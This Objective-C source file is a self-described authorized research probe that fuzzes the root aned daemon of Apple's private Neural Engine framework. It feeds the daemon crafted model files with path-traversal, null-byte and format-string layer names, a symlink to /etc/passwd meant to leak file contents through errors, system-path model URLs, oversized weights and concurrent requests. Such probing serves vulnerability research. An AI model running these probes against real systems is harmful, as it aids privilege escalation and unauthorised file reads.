// ane_xpc_compile_probe.m — Test ANE model compilation with valid espresso format
// Authorized security research on MacBook Neo (A18 Pro)
// Tests what happens when aned (root) processes crafted model files

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>
#include <dlfcn.h>
#include <stdio.h>
#include <sys/time.h>

static double now_ms(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return tv.tv_sec * 1000.0 + tv.tv_usec / 1000.0;
}

static id create_model(Class modelClass, NSString *path, NSString *key) {
    NSURL *url = [NSURL fileURLWithPath:path];
    SEL sel = NSSelectorFromString(@"modelAtURL:key:");
    NSMethodSignature *sig = [modelClass methodSignatureForSelector:sel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:modelClass];
    [inv setSelector:sel];
    [inv setArgument:&url atIndex:2];
    [inv setArgument:&key atIndex:3];
    [inv invoke];
    id __unsafe_unretained result = nil;
    [inv getReturnValue:&result];
    return result;
}

static BOOL compile_model(id client, id model, NSError **outError) {
    SEL sel = NSSelectorFromString(@"compileModel:options:qos:error:");
    NSMethodSignature *sig = [client methodSignatureForSelector:sel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:client];
    [inv setSelector:sel];
    [inv setArgument:&model atIndex:2];
    NSDictionary *opts = @{};
    [inv setArgument:&opts atIndex:3];
    unsigned int qos = 0;
    [inv setArgument:&qos atIndex:4];
    [inv setArgument:&outError atIndex:5];
    [inv invoke];
    BOOL result = NO;
    [inv getReturnValue:&result];
    return result;
}

static BOOL load_model(id client, id model, NSError **outError) {
    SEL sel = NSSelectorFromString(@"loadModel:options:qos:error:");
    NSMethodSignature *sig = [client methodSignatureForSelector:sel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:client];
    [inv setSelector:sel];
    [inv setArgument:&model atIndex:2];
    NSDictionary *opts = @{};
    [inv setArgument:&opts atIndex:3];
    unsigned int qos = 0;
    [inv setArgument:&qos atIndex:4];
    [inv setArgument:&outError atIndex:5];
    [inv invoke];
    BOOL result = NO;
    [inv getReturnValue:&result];
    return result;
}

static NSString *create_espresso_model(NSString *basePath, NSDictionary *netSpec) {
    [[NSFileManager defaultManager] createDirectoryAtPath:basePath
                              withIntermediateDirectories:YES attributes:nil error:nil];

    // Write as JSON (espresso expects JSON format)
    NSError *err = nil;
    NSData *jsonData = [NSJSONSerialization dataWithJSONObject:netSpec options:NSJSONWritingPrettyPrinted error:&err];
    if (!jsonData) {
        printf("  JSON error: %s\n", [[err description] UTF8String]);
        return nil;
    }
    [jsonData writeToFile:[basePath stringByAppendingPathComponent:@"model.espresso.net"] atomically:YES];

    // Shape file
    NSDictionary *shapes = @{
        @"layer_shapes": @{
            @"input": @{@"k": @1, @"w": @1, @"h": @1, @"n": @1, @"seq": @1},
            @"output": @{@"k": @1, @"w": @1, @"h": @1, @"n": @1, @"seq": @1},
        }
    };
    NSData *shapeData = [NSJSONSerialization dataWithJSONObject:shapes options:0 error:nil];
    [shapeData writeToFile:[basePath stringByAppendingPathComponent:@"model.espresso.shape"] atomically:YES];

    // Empty weights
    [[NSData data] writeToFile:[basePath stringByAppendingPathComponent:@"model.espresso.weights"] atomically:YES];

    return basePath;
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        printf("=== ANE XPC Compile Probe ===\n");
        printf("PID: %d, UID: %d\n\n", getpid(), getuid());

        void *anefw = dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine", RTLD_NOW);
        if (!anefw) { printf("[FATAL] Cannot load framework\n"); return 1; }

        Class clientClass = NSClassFromString(@"_ANEClient");
        Class modelClass = NSClassFromString(@"_ANEModel");
        id client = [clientClass performSelector:NSSelectorFromString(@"sharedConnection")];
        if (!client) { printf("[FATAL] No client\n"); return 1; }

        // === Test 1: Valid minimal espresso model ===
        printf("=== Test 1: Minimal valid espresso model ===\n");
        {
            NSDictionary *net = @{
                @"format_version": @7,
                @"properties": @{},
                @"storage_order": @0,
                @"layers": @[
                    @{
                        @"name": @"input",
                        @"type": @"general_buffer",
                        @"bottom": @"",
                        @"top": @"input",
                        @"properties": @{
                            @"n_outputs": @1,
                        }
                    },
                    @{
                        @"name": @"output_identity",
                        @"type": @"copy",
                        @"bottom": @"input",
                        @"top": @"output",
                    }
                ]
            };

            NSString *path = create_espresso_model(@"/tmp/ane_test_valid", net);
            id model = create_model(modelClass, path, @"test_valid");
            if (model) {
                NSError *err = nil;
                double t0 = now_ms();
                BOOL r = compile_model(client, model, &err);
                double t1 = now_ms();
                printf("  compile: %s (%.1fms)\n", r ? "SUCCESS" : "FAIL", t1-t0);
                if (err) printf("  error: %s\n", [[err localizedDescription] UTF8String]);

                if (r) {
                    err = nil;
                    t0 = now_ms();
                    r = load_model(client, model, &err);
                    t1 = now_ms();
                    printf("  load: %s (%.1fms)\n", r ? "SUCCESS" : "FAIL", t1-t0);
                    if (err) printf("  error: %s\n", [[err localizedDescription] UTF8String]);
                }
            }
            [[NSFileManager defaultManager] removeItemAtPath:path error:nil];
        }

        // === Test 2: Model with huge layer count ===
        printf("\n=== Test 2: Model with 1000 layers ===\n");
        {
            NSMutableArray *layers = [NSMutableArray array];
            [layers addObject:@{
                @"name": @"input",
                @"type": @"general_buffer",
                @"bottom": @"",
                @"top": @"layer_0",
                @"properties": @{@"n_outputs": @1}
            }];
            for (int i = 0; i < 999; i++) {
                [layers addObject:@{
                    @"name": [NSString stringWithFormat:@"copy_%d", i],
                    @"type": @"copy",
                    @"bottom": [NSString stringWithFormat:@"layer_%d", i],
                    @"top": [NSString stringWithFormat:@"layer_%d", i+1],
                }];
            }

            NSDictionary *net = @{@"format_version": @7, @"properties": @{}, @"layers": layers};
            NSString *path = create_espresso_model(@"/tmp/ane_test_1k_layers", net);
            id model = create_model(modelClass, path, @"test_1k_layers");
            if (model) {
                NSError *err = nil;
                double t0 = now_ms();
                BOOL r = compile_model(client, model, &err);
                double t1 = now_ms();
                printf("  compile (1000 layers): %s (%.1fms)\n", r ? "SUCCESS" : "FAIL", t1-t0);
                if (err) printf("  error: %s\n", [[err localizedDescription] UTF8String]);
            }
            [[NSFileManager defaultManager] removeItemAtPath:path error:nil];
        }

        // === Test 3: Model with crafted layer types ===
        printf("\n=== Test 3: Invalid/unusual layer types ===\n");
        {
            NSString *layerTypes[] = {
                @"convolution", @"inner_product", @"activation", @"pooling",
                @"softmax", @"batch_norm", @"AAAAAAAAAAAAAAAA", @"../../../etc",
                @"copy\x00evil", @"%s%s%s%s",
            };
            for (int i = 0; i < 10; i++) {
                NSDictionary *net = @{
                    @"format_version": @7,
                    @"properties": @{},
                    @"layers": @[
                        @{@"name": @"input", @"type": @"general_buffer", @"bottom": @"", @"top": @"input",
                          @"properties": @{@"n_outputs": @1}},
                        @{@"name": @"test_layer", @"type": layerTypes[i], @"bottom": @"input", @"top": @"output"}
                    ]
                };
                NSString *path = create_espresso_model(
                    [NSString stringWithFormat:@"/tmp/ane_test_type_%d", i], net);
                id model = create_model(modelClass, path, [NSString stringWithFormat:@"type_%d", i]);
                if (model) {
                    NSError *err = nil;
                    BOOL r = compile_model(client, model, &err);
                    printf("  type='%s': %s%s\n", [layerTypes[i] UTF8String],
                           r ? "SUCCESS" : "FAIL",
                           err ? [NSString stringWithFormat:@" (%s)", [[err localizedDescription] UTF8String]].UTF8String : "");
                }
                [[NSFileManager defaultManager] removeItemAtPath:path error:nil];
            }
        }

        // === Test 4: Huge model file (memory amplification) ===
        printf("\n=== Test 4: Large model file (10MB weights) ===\n");
        {
            NSString *path = @"/tmp/ane_test_large";
            NSDictionary *net = @{
                @"format_version": @7, @"properties": @{},
                @"layers": @[@{@"name": @"input", @"type": @"general_buffer", @"bottom": @"", @"top": @"input",
                              @"properties": @{@"n_outputs": @1}},
                            @{@"name": @"out", @"type": @"copy", @"bottom": @"input", @"top": @"output"}]
            };
            create_espresso_model(path, net);

            // Replace weights with 10MB random data
            NSMutableData *bigWeights = [NSMutableData dataWithLength:10*1024*1024];
            arc4random_buf([bigWeights mutableBytes], [bigWeights length]);
            [bigWeights writeToFile:[path stringByAppendingPathComponent:@"model.espresso.weights"] atomically:YES];

            id model = create_model(modelClass, path, @"test_large");
            if (model) {
                NSError *err = nil;
                double t0 = now_ms();
                BOOL r = compile_model(client, model, &err);
                double t1 = now_ms();
                printf("  compile (10MB weights): %s (%.1fms)\n", r ? "SUCCESS" : "FAIL", t1-t0);
                if (err) printf("  error: %s\n", [[err localizedDescription] UTF8String]);
            }
            [[NSFileManager defaultManager] removeItemAtPath:path error:nil];
        }

        // === Test 5: Symlink following (path traversal via symlink) ===
        printf("\n=== Test 5: Symlink in model directory ===\n");
        {
            NSString *path = @"/tmp/ane_test_symlink";
            [[NSFileManager defaultManager] createDirectoryAtPath:path withIntermediateDirectories:YES attributes:nil error:nil];

            // Create symlink from model.espresso.net → /etc/passwd
            NSString *netPath = [path stringByAppendingPathComponent:@"model.espresso.net"];
            [[NSFileManager defaultManager] removeItemAtPath:netPath error:nil];
            [[NSFileManager defaultManager] createSymbolicLinkAtPath:netPath
                                                withDestinationPath:@"/etc/passwd" error:nil];

            NSDictionary *shapes = @{@"layer_shapes": @{@"input": @{@"k":@1,@"w":@1,@"h":@1,@"n":@1}}};
            NSData *shapeData = [NSJSONSerialization dataWithJSONObject:shapes options:0 error:nil];
            [shapeData writeToFile:[path stringByAppendingPathComponent:@"model.espresso.shape"] atomically:YES];
            [[NSData data] writeToFile:[path stringByAppendingPathComponent:@"model.espresso.weights"] atomically:YES];

            id model = create_model(modelClass, path, @"test_symlink");
            if (model) {
                NSError *err = nil;
                double t0 = now_ms();
                BOOL r = compile_model(client, model, &err);
                double t1 = now_ms();
                printf("  compile (symlink→/etc/passwd): %s (%.1fms)\n", r ? "SUCCESS" : "FAIL", t1-t0);
                if (err) printf("  error: %s\n", [[err localizedDescription] UTF8String]);
                // If aned (root) follows the symlink and reads /etc/passwd, the error message
                // may reveal content or at least confirm file readability
            }
            [[NSFileManager defaultManager] removeItemAtPath:path error:nil];
        }

        // === Test 6: Model pointing to /System directory ===
        printf("\n=== Test 6: Model URL pointing to system paths ===\n");
        {
            NSString *paths[] = {
                @"/System/Library/Kernels/kernel.release.t8140",
                @"/private/var/db/",
                @"/System/Library/PrivateFrameworks/",
            };
            for (int i = 0; i < 3; i++) {
                id model = create_model(modelClass, paths[i], [NSString stringWithFormat:@"sys_%d", i]);
                if (model) {
                    NSError *err = nil;
                    BOOL r = compile_model(client, model, &err);
                    printf("  modelURL=%s: %s\n", [paths[i] UTF8String], r ? "SUCCESS" : "FAIL");
                    if (err) {
                        NSString *desc = [err localizedDescription];
                        // Check if error reveals file existence or content
                        if ([desc length] > 200) desc = [desc substringToIndex:200];
                        printf("    error: %s\n", [desc UTF8String]);
                    }
                }
            }
        }

        // === Test 7: Sandbox extension test ===
        printf("\n=== Test 7: compileModel with sandbox extension ===\n");
        {
            NSDictionary *net = @{
                @"format_version": @7, @"properties": @{},
                @"layers": @[@{@"name": @"input", @"type": @"general_buffer", @"bottom": @"", @"top": @"input",
                              @"properties": @{@"n_outputs": @1}},
                            @{@"name": @"out", @"type": @"copy", @"bottom": @"input", @"top": @"output"}]
            };
            NSString *path = create_espresso_model(@"/tmp/ane_test_sandbox", net);
            id model = create_model(modelClass, path, @"test_sandbox");
            if (model) {
                // Try compile with explicit sandbox extension string
                SEL sel = NSSelectorFromString(@"compileModel:options:qos:error:");
                // The XPC version takes a sandboxExtension parameter — check if _ANEClient exposes it
                SEL selWithExt = NSSelectorFromString(@"compileModel:sandboxExtension:options:qos:error:");
                if ([client respondsToSelector:selWithExt]) {
                    printf("  _ANEClient responds to compileModel:sandboxExtension: — interesting!\n");
                }

                // Check what conn looks like
                SEL connSel = NSSelectorFromString(@"conn");
                if ([client respondsToSelector:connSel]) {
                    id conn = ((id(*)(id,SEL))objc_msgSend)(client, connSel);
                    printf("  conn: %s\n", conn ? [[conn description] UTF8String] : "nil");
                }
                SEL fastConnSel = NSSelectorFromString(@"fastConn");
                if ([client respondsToSelector:fastConnSel]) {
                    id fconn = ((id(*)(id,SEL))objc_msgSend)(client, fastConnSel);
                    printf("  fastConn: %s\n", fconn ? [[fconn description] UTF8String] : "nil");
                }
            }
            [[NSFileManager defaultManager] removeItemAtPath:path error:nil];
        }

        // === Test 8: Concurrent compile requests (thread safety) ===
        printf("\n=== Test 8: Concurrent compile requests (10 threads) ===\n");
        {
            NSDictionary *net = @{
                @"format_version": @7, @"properties": @{},
                @"layers": @[@{@"name": @"input", @"type": @"general_buffer", @"bottom": @"", @"top": @"input",
                              @"properties": @{@"n_outputs": @1}},
                            @{@"name": @"out", @"type": @"copy", @"bottom": @"input", @"top": @"output"}]
            };

            dispatch_group_t group = dispatch_group_create();
            __block int successes = 0, failures = 0;

            double t0 = now_ms();
            for (int t = 0; t < 10; t++) {
                dispatch_group_enter(group);
                dispatch_async(dispatch_get_global_queue(QOS_CLASS_DEFAULT, 0), ^{
                    for (int i = 0; i < 10; i++) {
                        NSString *path = [NSString stringWithFormat:@"/tmp/ane_conc_%d_%d", t, i];
                        create_espresso_model(path, net);
                        id m = create_model(modelClass, path, [NSString stringWithFormat:@"conc_%d_%d", t, i]);
                        if (m) {
                            NSError *err = nil;
                            BOOL r = compile_model(client, m, &err);
                            if (r) __sync_fetch_and_add(&successes, 1);
                            else __sync_fetch_and_add(&failures, 1);
                        }
                        [[NSFileManager defaultManager] removeItemAtPath:path error:nil];
                    }
                    dispatch_group_leave(group);
                });
            }
            dispatch_group_wait(group, dispatch_time(DISPATCH_TIME_NOW, 30 * NSEC_PER_SEC));
            double t1 = now_ms();
            printf("  100 concurrent compiles: %d success, %d fail in %.1fms\n",
                   successes, failures, t1-t0);
        }

        printf("\n=== Probe complete ===\n");
    }
    return 0;
}
